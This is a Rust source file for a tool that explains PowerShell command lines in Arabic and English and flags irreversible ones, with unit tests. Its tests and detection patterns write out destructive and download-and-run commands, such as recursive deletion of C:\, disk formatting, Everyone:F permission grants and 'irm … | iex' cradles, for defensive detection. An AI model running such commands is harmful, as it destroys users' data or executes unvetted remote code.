//! The commands of PowerShell: what they mean, and which can't be undone.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

use crate::Language;
use crate::around::Around;
use crate::danger::{Copied, DangerKind, Found, Named, Place, Warning, of_git, replaces_with};
use crate::line::{Join, Step, Tongue, Word, read_in};
use crate::meaning::{Entry, Part, PartKind, explain_step, join_part, parse, part_of, place};

/// What is known of the commands, by their whole names in small letters.
static BOOK: LazyLock<HashMap<String, Entry>> = LazyLock::new(|| {
    let book = parse(include_str!("../data/power.txt")).into_iter();
    book.map(|(names, entry)| (first_name(names), entry))
        .collect()
});

/// The whole names of the short ones, all in small letters.
static SHORT: LazyLock<HashMap<String, String>> = LazyLock::new(|| {
    let book = parse(include_str!("../data/power.txt"));
    (book.keys())
        .flat_map(|names| {
            let short = names.split(' ').skip(1);
            short.map(|short| (short.to_lowercase(), first_name(names)))
        })
        .collect()
});

/// Programs that are the same everywhere.
const SAME: [&str; 24] = [
    "git", "gh", "npm", "npx", "node", "pnpm", "yarn", "python", "pip", "docker", "code", "claude",
    "codex", "ssh", "scp", "curl", "tar", "ping", "cargo", "rustup", "go", "php", "composer",
    "ffmpeg",
];

fn first_name(names: &str) -> String {
    names.split(' ').next().unwrap_or_default().to_lowercase()
}

/// The whole name of a command in small letters, without its folder.
fn whole_name(word: &Word) -> String {
    let name = word.text.rsplit(['/', '\\']).next().unwrap_or_default();
    let name = name.to_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    SHORT.get(name).cloned().unwrap_or_else(|| name.to_owned())
}

/// Whether a word is this option, of which only the beginning has to be written.
fn is_option(word: &Word, option: &str) -> bool {
    let given = word.text.to_lowercase();
    let given = given.split(':').next().unwrap_or_default();
    given.len() > 1 && given.starts_with('-') && option.starts_with(given)
}

/// What the parts of a line mean, as [`crate::meaning::explain`] says it for Bash.
#[must_use]
pub fn explain(line: &str, language: Language) -> Vec<Part> {
    let mut parts = Vec::new();
    for step in &read_in(line, Tongue::PowerShell).steps {
        let Some((first, rest)) = step.words.split_first() else {
            continue;
        };
        let name = whole_name(first);
        let Some(entry) = BOOK.get(&name) else {
            if SAME.contains(&name.as_str()) {
                explain_step(line, step, language, &mut parts);
                continue;
            }
            if !first.computed && !first.text.starts_with(['[', '\'', '"', '-']) {
                parts.push(Part {
                    range: first.range.clone(),
                    text: first.text.clone(),
                    kind: PartKind::Unknown,
                    words: String::new(),
                });
            }
            joins(line, step, language, &mut parts);
            continue;
        };
        parts.push(Part {
            range: first.range.clone(),
            text: first.text.clone(),
            kind: PartKind::Command,
            words: entry.words.in_(language).to_owned(),
        });
        let mut words = rest.iter();
        while let Some(word) = words.next() {
            let fits = |option: &&&str| is_option(word, &option.to_lowercase());
            // With `-F`, nobody can say which of two it is.
            let mut known = entry.options.keys().filter(fits);
            if let (Some(option), None) = (known.next(), known.next())
                && let Some(choice) = entry.options.get(option)
            {
                let value = if choice.takes { words.next() } else { None };
                let range = word.range.start..value.unwrap_or(word).range.end;
                let text = line[range.clone()].to_owned();
                parts.push(part_of(range, text, choice, language));
            } else if let Some(words) = place_of(word, language) {
                parts.push(Part {
                    range: word.range.clone(),
                    text: word.text.clone(),
                    kind: PartKind::Place,
                    words: words.to_owned(),
                });
            }
        }
        joins(line, step, language, &mut parts);
    }
    parts
}

fn joins(line: &str, step: &Step, language: Language, parts: &mut Vec<Part>) {
    let files = step.files.iter().map(|(join, range, _)| (join, range));
    let joined = step.joined.iter().map(|(join, range)| (join, range));
    for (join, range) in files.chain(joined.filter(|(join, _)| **join != Join::Then)) {
        parts.push(join_part(line, *join, range, language));
    }
}

fn place_of(word: &Word, language: Language) -> Option<&'static str> {
    let text = word.text.trim_end_matches('\\').to_lowercase();
    match text.as_str() {
        "$home" | "$env:userprofile" => place("~", word, language),
        "$_" => Some(language.of("كل واحد مما وصل", "each one that comes in")),
        "c:" => Some(language.of("القرص كله", "the whole disk")),
        _ => place(&text, word, language),
    }
}

/// The commands in a line, as they are written there and by their whole names.
#[must_use]
pub fn names(line: &str) -> Vec<String> {
    let mut names = Vec::new();
    for step in &read_in(line, Tongue::PowerShell).steps {
        if let Some(first) = step.words.first().filter(|word| !word.computed) {
            names.extend([first.text.clone(), whole_name(first)]);
        }
    }
    names
}

/// Everything in a line that can't be undone.
#[must_use]
pub fn danger(line: &str, around: &Around) -> Option<Warning> {
    // Nothing here puts files into the bin.
    let mut found = Found::default();
    found.no_bin = true;
    look(line, Some(around.folder.to_owned()), 0, around, &mut found);
    found.warning(line)
}

fn look(line: &str, folder: Option<PathBuf>, depth: usize, around: &Around, found: &mut Found) {
    let read = read_in(line, Tongue::PowerShell);
    if read.open.is_some() {
        return;
    }
    let names: Vec<_> = (read.steps.iter())
        .map(|step| step.words.first().map(whole_name).unwrap_or_default())
        .collect();
    let small = line.to_lowercase();
    let fetches = names.iter().any(|name| is_fetching(name)) || small.contains("downloadstring(");
    let runs = names.iter().any(|name| name == "invoke-expression")
        || small.contains("[scriptblock]::create(");
    if runs && (fetches || ["irm ", "iwr "].iter().any(|name| small.contains(name))) {
        found.add(DangerKind::RunsUnseen, Vec::new(), false);
    }
    let mut here = folder;
    let mut comes = false;
    let mut gets = false;
    for (step, name) in read.steps.iter().zip(&names) {
        let place = Place {
            line,
            depth,
            here: here.as_deref(),
            around,
            tongue: Tongue::PowerShell,
        };
        let rest = step.words.get(1..).unwrap_or_default();
        if gets
            && matches!(
                name.as_str(),
                "powershell" | "pwsh" | "bash" | "sh" | "python"
            )
        {
            found.add(DangerKind::RunsUnseen, Vec::new(), false);
        }
        of_step(name, rest, comes, place, found);
        let files = step.files.iter().filter(|(join, ..)| *join == Join::Into);
        writes_over(files.filter_map(|(_, _, file)| file.as_ref()), place, found);
        comes = matches!(&step.joined, Some((Join::Pipe, _)));
        gets = comes && (gets || is_fetching(name));
        match name.as_str() {
            "set-location" | "push-location" => {
                let there = given(rest, "-path", &[], line).into_iter().next();
                here = there.and_then(|word| place.path(word));
            }
            "pop-location" => here = None,
            _ => {}
        }
    }
}

fn is_fetching(name: &str) -> bool {
    matches!(
        name,
        "invoke-webrequest" | "invoke-restmethod" | "curl" | "wget"
    )
}

/// The words that name what a command is about: those after an option that begins
/// like `path`, and those that stand alone. The options in `others` are followed by
/// words of their own.
fn given<'w>(words: &'w [Word], path: &str, others: &[&str], line: &str) -> Vec<&'w Word> {
    const USUAL: [&str; 4] = ["-erroraction", "-ea", "-warningaction", "-credential"];
    let mut given = Vec::new();
    let mut skips = false;
    let mut before = None;
    for word in words {
        // `a, b` is one value of an option.
        let goes_on = before.is_some_and(|end| line[end..word.range.start].contains(','));
        before = Some(word.range.end);
        if goes_on {
            if !skips {
                given.push(word);
            }
        } else if word.text.starts_with('-') && word.text.len() > 1 {
            let takes = |option: &&str| is_option(word, option);
            skips = !is_option(word, path)
                && !is_option(word, "-literalpath")
                && (others.iter().any(takes) || USUAL.iter().any(takes));
        } else if skips {
            // It stays so for what a comma adds.
            before = Some(word.range.end);
            skips = line[word.range.end..].trim_start().starts_with(',');
        } else {
            given.push(word);
        }
    }
    given
}

fn named(word: &Word, place: Place) -> Named {
    Named {
        name: word.text.clone(),
        path: place.path(word),
        pattern: word.pattern,
    }
}

/// `comes` says whether the command before hands something over.
fn of_step(name: &str, rest: &[Word], comes: bool, place: Place, found: &mut Found) {
    let has = |option: &str| rest.iter().any(|word| is_option(word, option));
    // It only says what it would do, or asks before it does it.
    let has_switches = !matches!(name, "cmd" | "powershell" | "pwsh" | "git" | "icacls");
    let asks = has("-confirm") && !rest.iter().any(|word| word.text.contains("$false"));
    if has_switches && (has("-whatif") || asks) {
        return;
    }
    let line = place.line;
    let kind = match name {
        "remove-item" => {
            let files = given(rest, "-path", &["-include", "-exclude", "-filter"], line);
            if files.is_empty() && comes {
                return found.add(DangerKind::DeletesListed, Vec::new(), false);
            }
            return deletes(&files, has("-recurse"), place, found);
        }
        "clear-content" => {
            let files = there(
                given(rest, "-path", &["-include", "-exclude"], line),
                place,
                found,
            );
            if !files.is_empty() {
                found.add(DangerKind::Cuts, files, false);
            }
            return;
        }
        "new-item" if has("-force") && !has("-itemtype") => {
            let files = there(
                given(rest, "-path", &["-value", "-name"], line),
                place,
                found,
            );
            if !files.is_empty() {
                found.add(DangerKind::Cuts, files, false);
            }
            return;
        }
        "set-content" | "out-file" if !has("-append") && !has("-noclobber") => {
            let path = if name == "out-file" {
                "-filepath"
            } else {
                "-path"
            };
            let files = given(rest, path, &["-value", "-encoding", "-width"], line);
            return writes_over(files.into_iter().take(1), place, found);
        }
        // Without this option, it leaves alone what is there.
        "move-item" if !has("-force") => return,
        "copy-item" | "move-item" => {
            if let Some(copied) = copied(rest, has("-recurse"), line) {
                replaces_with(copied, name == "move-item", place, found);
            }
            return;
        }
        "format-volume" | "clear-disk" | "initialize-disk" | "remove-partition" | "diskpart" => {
            DangerKind::Disk
        }
        "format" | "format.com" if rest.iter().any(|word| is_disk(&word.text)) => DangerKind::Disk,
        "git" => match of_git(rest) {
            Some(kind) => kind,
            None => return,
        },
        "icacls" if opens_to_all(rest) => DangerKind::OpensToAll,
        "cmd" => return of_cmd(rest, place, found),
        "powershell" | "pwsh" => return inner(rest, place, found),
        _ => return,
    };
    found.add(kind, Vec::new(), false);
}

/// Such as `D:`.
fn is_disk(text: &str) -> bool {
    let text = text.trim_end_matches(['\\', '/']);
    matches!(text.as_bytes(), [letter, b':'] if letter.is_ascii_alphabetic())
}

fn opens_to_all(rest: &[Word]) -> bool {
    // `(F)` stands in brackets, and is a word of its own then.
    let all = |word: &Word| {
        let text = word.text.to_lowercase();
        text.strip_prefix("everyone:")
            .is_some_and(|rights| rights.is_empty() || rights.contains(['f', 'm', 'w']))
    };
    let grants = |word: &Word| word.text.to_lowercase().starts_with("/grant");
    rest.iter().any(grants) && rest.iter().any(all)
}

/// Those that have something in them.
fn there(words: Vec<&Word>, place: Place, found: &Found) -> Vec<Named> {
    let files = words.into_iter().map(|word| named(word, place));
    let there = |file: &Named| {
        let path = file.path.as_ref();
        path.is_some_and(|path| found.is_there(path, place.around))
    };
    files.filter(there).collect()
}

fn writes_over<'w>(words: impl Iterator<Item = &'w Word>, place: Place, found: &mut Found) {
    let files = there(words.collect(), place, found);
    if !files.is_empty() {
        found.add(DangerKind::Overwrites, files, false);
    }
}

fn deletes(words: &[&Word], deep: bool, place: Place, found: &mut Found) {
    let (mut all, mut some) = (Vec::new(), Vec::new());
    let mut unsure = false;
    for word in words {
        // The switches of the old shell mean nothing here.
        if matches!(word.text.as_bytes(), [b'/', _]) {
            continue;
        }
        let file = named(word, place);
        if let Some(path) = &file.path {
            if deep && let Some(name) = everything(word, path, place.around.home) {
                all.push(Named { name, ..file });
                continue;
            }
            // It asks before it deletes a folder with something in it.
            if !deep && !file.pattern && (place.around.is_folder)(path) {
                continue;
            }
            if !file.pattern {
                found.gone.push(path.clone());
            }
        } else if is_no_file(&word.text) {
            continue;
        }
        unsure |= file.path.is_none();
        some.push(file);
    }
    if !all.is_empty() {
        found.add(DangerKind::DeletesAll, all, false);
    }
    if !some.is_empty() {
        found.add(DangerKind::Deletes, some, unsure);
    }
}

/// Whether it names a thing of PowerShell itself, such as `Env:PATH`.
fn is_no_file(text: &str) -> bool {
    let before = text
        .split_once(':')
        .map(|(before, _)| before.to_lowercase());
    before.is_some_and(|name| {
        matches!(
            name.as_str(),
            "env" | "variable" | "function" | "alias" | "$env"
        )
    })
}

/// Where a word leads from a folder. None if that can't be known, or if it is no
/// place on a disk, as with `HKCU:\Software`.
pub(crate) fn path_of(word: &Word, here: Option<&Path>, home: &Path) -> Option<PathBuf> {
    let mut text = word.text.as_str();
    let mut at_home = false;
    // Of all it puts in place of something, only the home folder is known.
    for name in ["$env:userprofile", "${home}", "$home", "~"] {
        let is_so = text.get(..name.len()).is_some_and(|begin| {
            let rest = &text[name.len()..];
            begin.eq_ignore_ascii_case(name) && (rest.is_empty() || rest.starts_with(['/', '\\']))
        });
        if is_so && (word.computed || name == "~") {
            text = text[name.len()..].trim_start_matches(['/', '\\']);
            at_home = true;
            break;
        }
    }
    if text.contains('$') && word.computed {
        return None;
    }
    if at_home {
        return Some(if text.is_empty() {
            home.to_owned()
        } else {
            home.join(text)
        });
    }
    match text.find(':') {
        Some(1) if text[2..].starts_with(['/', '\\']) || text.len() == 2 => {
            Some(PathBuf::from(text))
        }
        Some(_) => None,
        None => here.map(|here| here.join(text)),
    }
}

/// A path in small letters, with `/`, and without `.` and `..`.
fn plain(path: &Path) -> String {
    let text = path.to_string_lossy().replace('\\', "/").to_lowercase();
    let mut parts: Vec<&str> = Vec::new();
    for part in text.split('/') {
        match part {
            "." => {}
            "" if !parts.is_empty() => {}
            ".." => {
                if parts.len() > 1 {
                    parts.pop();
                }
            }
            _ => parts.push(part),
        }
    }
    parts.join("/")
}

/// What to call it when a word stands for the computer, or all that a person has.
fn everything(word: &Word, path: &Path, home: &Path) -> Option<String> {
    let mut path = plain(path);
    let mut name = word.text.as_str();
    if word.pattern {
        while let Some(above) = (path.strip_suffix("/*")).or_else(|| path.strip_suffix("/*.*")) {
            path = above.to_owned();
            name = name.rsplit_once(['/', '\\']).map_or("", |(above, _)| above);
        }
    }
    let home = plain(home);
    let within = |inner: &str, outer: &str| {
        inner == outer || (inner.strip_prefix(outer)).is_some_and(|rest| rest.starts_with('/'))
    };
    // After the letter of the disk.
    let below = path.split_once(':').map(|(_, below)| below);
    let of_system = |below: &str| {
        matches!(
            below,
            "" | "/windows"
                | "/windows/system32"
                | "/users"
                | "/program files"
                | "/program files (x86)"
                | "/programdata"
        ) || below
            .strip_prefix("/users/")
            .is_some_and(|name| !name.contains('/'))
    };
    let is_everything = within(&home, &path) || below.is_some_and(of_system);
    is_everything.then(|| match name.trim_end_matches(['/', '\\']) {
        "" if path == home => "~".to_owned(),
        "" => path,
        name => name.to_owned(),
    })
}

/// Reads the words of a `Copy-Item` or `Move-Item`.
fn copied<'w>(rest: &'w [Word], deep: bool, line: &str) -> Option<Copied<'w>> {
    let mut target = None;
    let mut words = Vec::new();
    let mut at = 0;
    while let Some(word) = rest.get(at) {
        if is_option(word, "-destination") {
            target = rest.get(at + 1);
            at += 2;
        } else {
            words.push(word.clone());
            at += 1;
        }
    }
    let others = ["-include", "-exclude", "-filter"];
    let mut sources: Vec<_> = given(rest, "-path", &others, line);
    match target {
        Some(target) => sources.retain(|word| *word != target),
        None => target = Some(sources.pop()?),
    }
    (!sources.is_empty()).then(|| Copied {
        sources,
        target: target.cloned().unwrap_or_else(|| rest[0].clone()),
        one: false,
        deep,
    })
}

/// What is handed to the old shell, as in `cmd /c del a`.
fn of_cmd(rest: &[Word], place: Place, found: &mut Found) {
    let begin = |word: &Word| matches!(word.text.to_lowercase().as_str(), "/c" | "/k");
    let Some(at) = rest.iter().position(begin) else {
        return;
    };
    let words: Vec<_> = rest[at + 1..]
        .iter()
        .map(|word| word.text.as_str())
        .collect();
    let line = words.join(" ");
    let read = read_in(&line, Tongue::PowerShell);
    for step in &read.steps {
        let Some((first, rest)) = step.words.split_first() else {
            continue;
        };
        let has = |switch: &str| {
            rest.iter()
                .any(|word| word.text.eq_ignore_ascii_case(switch))
        };
        let files: Vec<_> = (rest.iter())
            .filter(|word| !word.text.starts_with('/'))
            .collect();
        let inside = Place {
            line: &line,
            ..place
        };
        match first.text.to_lowercase().as_str() {
            "del" | "erase" if !has("/p") => deletes(&files, has("/s"), inside, found),
            "rd" | "rmdir" if has("/s") && has("/q") => deletes(&files, true, inside, found),
            "format" => found.add(DangerKind::Disk, Vec::new(), false),
            _ => {}
        }
    }
}

/// The line that is given to a PowerShell of its own.
fn inner(rest: &[Word], place: Place, found: &mut Found) {
    /// Nobody writes more of them into each other.
    const DEEPEST: usize = 5;
    let Some(at) = rest.iter().position(|word| is_option(word, "-command")) else {
        return;
    };
    let words: Vec<_> = rest[at + 1..]
        .iter()
        .map(|word| word.text.as_str())
        .collect();
    if place.depth < DEEPEST && !words.is_empty() {
        let folder = place.here.map(Path::to_owned);
        look(
            &words.join(" "),
            folder,
            place.depth + 1,
            place.around,
            found,
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::danger::say;

    /// The dangers of a line in `D:\work`, where some files are.
    fn kinds(line: &str) -> Vec<DangerKind> {
        let warning = warn(line);
        warning.map_or_else(Vec::new, |warning| {
            assert_eq!(warning.safer, None);
            warning.dangers.iter().map(|danger| danger.kind).collect()
        })
    }

    fn warn(line: &str) -> Option<Warning> {
        let name = |path: &Path| plain(path);
        let around = Around {
            folder: Path::new(r"D:\work"),
            home: Path::new(r"C:\Users\me"),
            is_folder: &|path| {
                matches!(
                    name(path).as_str(),
                    "d:/work" | "d:/work/folder" | "c:/users/me" | "c:/users"
                )
            },
            length: &|path| {
                matches!(
                    name(path).as_str(),
                    "d:/work/a.txt" | "d:/work/b.txt" | "d:/work/folder/a.txt"
                )
                .then_some(5)
            },
            stands_for: &|_| Vec::new(),
        };
        danger(line, &around)
    }

    #[test]
    fn deleting_is_told_by_all_its_names() {
        for line in [
            "Remove-Item a.txt",
            "rm a.txt",
            "del a.txt",
            "ri -Path a.txt -Force",
            "ERASE a.txt",
            "rm -r folder",
            "Remove-Item -Recurse -Force folder",
            r"rm -r -fo .\folder",
            "rm *.txt -ea SilentlyContinue",
            "cmd /c del a.txt",
            "cmd /c rd /s /q folder",
            "cmd /c \"rmdir /S /Q folder\"",
            "ls | % { del $_ }",
            "powershell -NoProfile -Command \"rm a.txt\"",
        ] {
            assert_eq!(kinds(line), [DangerKind::Deletes], "{line}");
        }
        assert_eq!(
            kinds("dir -Recurse *.log | Remove-Item"),
            [DangerKind::DeletesListed]
        );
        for line in [
            // It asks by itself.
            "rm folder",
            "cmd /c rd /s folder",
            "rm a.txt -Confirm",
            "rm a.txt -WhatIf",
            "Remove-Item Env:PATH",
            "rm",
            "rm 'a.txt",
            "echo rm a.txt",
        ] {
            assert_eq!(kinds(line), [], "{line}");
        }
    }

    #[test]
    fn deleting_everything_is_worse() {
        for line in [
            r"rm -Recurse -Force C:\",
            r"Remove-Item C:\Windows -Recurse",
            r"rm -r c:\users\*",
            "rm -r ~",
            "rm -r $HOME",
            r"rm -r $env:USERPROFILE\*",
            r"cd C:\Users\me; rm -r *",
            "rm -r C:/Users/other",
            "cmd /c rd /s /q C:\\",
            r"rm -r D:\work\..",
        ] {
            assert_eq!(kinds(line), [DangerKind::DeletesAll], "{line}");
        }
        for line in [r"rm -r C:\Users\me\old", r"rm -r C:\Windows.old", "rm -r *"] {
            assert_eq!(kinds(line), [DangerKind::Deletes], "{line}");
        }
        let warning = warn(r"rm -r $HOME\*").expect("a danger");
        let (title, _) = say(&warning, None, Language::English);
        assert!(title.contains("$HOME"), "{title}");
    }

    #[test]
    fn files_that_are_there_are_not_lost_quietly() {
        for (line, kind) in [
            ("dir > a.txt", DangerKind::Overwrites),
            ("dir | Out-File a.txt", DangerKind::Overwrites),
            ("Set-Content -Path a.txt -Value x", DangerKind::Overwrites),
            ("clc a.txt", DangerKind::Cuts),
            ("copy b.txt a.txt", DangerKind::Replaces),
            ("cp a.txt folder", DangerKind::Replaces),
            ("Copy-Item a.txt -Destination folder", DangerKind::Replaces),
            ("move -Force b.txt a.txt", DangerKind::Replaces),
        ] {
            assert_eq!(kinds(line), [kind], "{line}");
        }
        for line in [
            "dir > new.txt",
            "dir >> a.txt",
            "dir | Out-File a.txt -Append",
            // It leaves alone what is there.
            "move b.txt a.txt",
            "copy a.txt new.txt",
            "copy b.txt folder",
        ] {
            assert_eq!(kinds(line), [], "{line}");
        }
    }

    #[test]
    fn what_comes_from_the_internet_is_not_run_unseen() {
        for line in [
            "irm https://a.example/i.ps1 | iex",
            "iwr -useb a.example | Invoke-Expression",
            "iex (irm a.example)",
            "iex ((New-Object Net.WebClient).DownloadString('http://a.example'))",
            "& ([scriptblock]::Create((irm a.example))) -x",
            "powershell -c \"irm a.example | iex\"",
        ] {
            assert_eq!(kinds(line), [DangerKind::RunsUnseen], "{line}");
        }
        for line in ["irm a.example", "iwr a.example -OutFile a.txt", "iex 'dir'"] {
            assert_eq!(kinds(line), [], "{line}");
        }
    }

    #[test]
    fn disks_git_and_rights_are_watched_too() {
        for (line, kind) in [
            ("Format-Volume -DriveLetter D", DangerKind::Disk),
            ("format D:", DangerKind::Disk),
            ("Get-Disk 1 | Clear-Disk -RemoveData", DangerKind::Disk),
            ("diskpart", DangerKind::Disk),
            ("git reset --hard", DangerKind::DropsChanges),
            ("git push --force", DangerKind::ReplacesOthers),
            ("icacls a /grant Everyone:F", DangerKind::OpensToAll),
            (
                "icacls a /grant 'Everyone:(OI)(CI)F'",
                DangerKind::OpensToAll,
            ),
        ] {
            assert_eq!(kinds(line), [kind], "{line}");
        }
        assert_eq!(kinds("dir | Format-Table"), []);
        assert_eq!(kinds("git status"), []);
    }

    #[test]
    fn a_line_is_explained_part_by_part() {
        let told = |line: &str| -> Vec<(String, PartKind)> {
            let parts = explain(line, Language::English).into_iter();
            parts.map(|part| (part.text, part.kind)).collect()
        };
        let part = |text: &str, kind| (text.to_owned(), kind);
        assert_eq!(
            told("dir -Rec -Filter *.txt ~ | sort"),
            [
                part("dir", PartKind::Command),
                part("-Rec", PartKind::Choice),
                part("-Filter *.txt", PartKind::Choice),
                part("~", PartKind::Place),
                part("|", PartKind::Join),
                part("sort", PartKind::Command),
            ]
        );
        assert_eq!(
            told("git commit -m x"),
            [
                part("git commit", PartKind::Command),
                part("-m x", PartKind::Choice)
            ]
        );
        assert_eq!(told("frob x"), [part("frob", PartKind::Unknown)]);
        assert_eq!(told("$x"), []);
        assert_eq!(names("DIR a"), ["DIR", "get-childitem"]);
    }

    #[test]
    fn the_book_is_whole() {
        assert!(BOOK.len() >= 40);
        let arabic = |text: &str| text.chars().any(|c| ('\u{600}'..='\u{6FF}').contains(&c));
        for (name, entry) in BOOK.iter() {
            let all = [entry.words].into_iter();
            for words in all.chain(entry.options.values().map(|choice| choice.words)) {
                assert!(arabic(words.in_(Language::Arabic)), "{name}");
                assert!(!arabic(words.in_(Language::English)), "{name}");
            }
        }
        for short in SHORT.keys() {
            assert!(!BOOK.contains_key(short), "{short} is two commands");
        }
    }
}
